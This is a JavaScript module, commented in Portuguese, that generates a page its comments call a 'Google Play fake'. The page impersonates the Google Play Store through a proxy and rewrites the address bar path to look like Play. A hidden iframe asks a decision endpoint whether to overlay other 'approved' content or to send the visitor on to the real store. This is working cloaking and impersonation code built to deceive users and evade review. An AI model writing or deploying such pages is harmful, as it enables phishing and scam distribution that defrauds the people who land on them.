// ================================================================
// 🎮 play-page.js — a "Google Play fake" (as duas páginas da Vercel)
//
// Portado fielmente do .html original
// ("depois pra primiera pagina vercel vem pra essa pagina...").
// A única mudança é o CONFIG virar parâmetros: na Namecheap a base
// era wlonlineglobal.online; no Worker é a própria origem do worker.
// A segunda página da Vercel era idêntica (só faltava \n final),
// então uma só função parametrizada cobre as duas.
// ================================================================

/**
 * Gera o HTML da página "Google Play fake".
 * @param {object} [opts]
 * @param {string} [opts.playStoreUrl]   URL real da Play Store
 * @param {string} [opts.playStorePath]  path falso aplicado na URL quando top-level
 * @param {string} [opts.origin]         origem do worker (blog/proxy moram aqui)
 * @param {string} [opts.blogPath]       caminho do endpoint de decisão
 * @param {string} [opts.proxyPath]      caminho do proxy
 * @param {string} [opts.approvedUrl]    destino quando aprovado (fallback no client)
 * @returns {string}
 */
export function renderPlayPage(opts = {}) {
  const PLAY_STORE_URL = opts.playStoreUrl
    || 'https://play.google.com/store/apps?hl=pt_BR';
  const PLAY_STORE_PATH = opts.playStorePath || '/store/apps?hl=pt_BR';
  const LANG = opts.lang || 'pt-BR';
  const BLOG_ORIGIN = opts.origin || '';
  const BLOG_URL = BLOG_ORIGIN + (opts.blogPath || '/check');
  const PROXY_URL = BLOG_ORIGIN + (opts.proxyPath || '/proxy');
  // Usado como rede de segurança caso o checkFrame não responda.
  const APPROVED_FALLBACK = opts.approvedUrl || '';

  return `<!DOCTYPE html>
<html lang="${LANG}">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>Google Play</title>
<style>
  html, body {
    margin: 0; padding: 0;
    width: 100%; height: 100%;
    overflow: hidden; background: #fff;
  }
  /* playFrame é fixed/inset:0 → preenche 100% da área do nosso iframe.
     Quando trocarmos o src pra URL aprovada (via proxy), ele "cola por cima"
     do Play fake — o conteúdo aprovado toma toda a área visível. */
  #playFrame {
    position: fixed;
    top: 0; left: 0;
    width: 100%; height: 100vh;
    border: 0; z-index: 1;
    background: #fff;
  }
  #checkFrame {
    position: absolute;
    left: -9999px;
    width: 0; height: 0;
    border: 0; visibility: hidden;
  }
</style>
</head>
<body>

<iframe id="playFrame"  src="about:blank" allow="clipboard-write; encrypted-media"></iframe>
<iframe id="checkFrame" src="about:blank"></iframe>

<script>
(function () {
  // ═════════════════════════════════════════════════════════════
  // ⚙️ CONFIG
  // ═════════════════════════════════════════════════════════════
  var PLAY_STORE_URL  = ${JSON.stringify(PLAY_STORE_URL)};
  var PLAY_STORE_PATH = ${JSON.stringify(PLAY_STORE_PATH)};
  var BLOG_ORIGIN     = ${JSON.stringify(BLOG_ORIGIN)};
  var BLOG_URL        = ${JSON.stringify(BLOG_URL)};
  var PROXY_URL       = ${JSON.stringify(PROXY_URL)};
  var APPROVED_FALLBACK = ${JSON.stringify(APPROVED_FALLBACK)};

  // Path falso na URL (só em top-level)
  if (window.top === window.self) {
    try { history.replaceState(null, '', PLAY_STORE_PATH); } catch (e) {}
  }

  var playFrame  = document.getElementById('playFrame');
  var checkFrame = document.getElementById('checkFrame');

  // Play fake visível de cara
  playFrame.src = PROXY_URL + '?ts=' + Date.now() + '&r=' + Math.random();

  var timeoutId = setTimeout(function () {
    if (window.top === window.self) {
      window.location.replace(PLAY_STORE_URL);
    }
  }, 8000);

  checkFrame.src = BLOG_URL + '?ts=' + Date.now() + '&r=' + Math.random();

  window.addEventListener('message', function (ev) {
    if (BLOG_ORIGIN && ev.origin !== BLOG_ORIGIN) return;

    var data = ev.data;
    if (!data) return;
    if (typeof data === 'string') {
      try { data = JSON.parse(data); } catch (e) { return; }
    }
    if (data.type !== 'blogs_decision') return;

    clearTimeout(timeoutId);

    var target = data.url || APPROVED_FALLBACK;

    if (data.approved && target) {
      // ✅ APROVADO
      // Carrega o conteúdo aprovado no playFrame (que é fixed/inset:0)
      // → "cola por cima" do Play fake, ocupando toda a área visível.
      // Sem window.top.location: dentro do Google Sites isso estourava
      // o iframe e abria aba nova; queremos navegar SÓ dentro dele.
      playFrame.src = PROXY_URL
                    + '?url=' + encodeURIComponent(target)
                    + '&ts=' + Date.now()
                    + '&r=' + Math.random();
    } else {
      // ❌ REPROVADO
      if (window.top === window.self) {
        // Top-level: vai pro Play real (URL bar mostra play.google.com)
        window.location.replace(PLAY_STORE_URL);
      } else {
        // Dentro de iframe: recarrega o Play fake via proxy
        // (navegar pra play.google.com daria "conexão recusada")
        playFrame.src = PROXY_URL + '?ts=' + Date.now() + '&r=' + Math.random();
      }
    }
  });
})();
</script>

<noscript>
  <iframe src="${PROXY_URL}"
          style="position:fixed;top:0;left:0;width:100%;height:100vh;border:0;"></iframe>
</noscript>
</body>
</html>`;
}
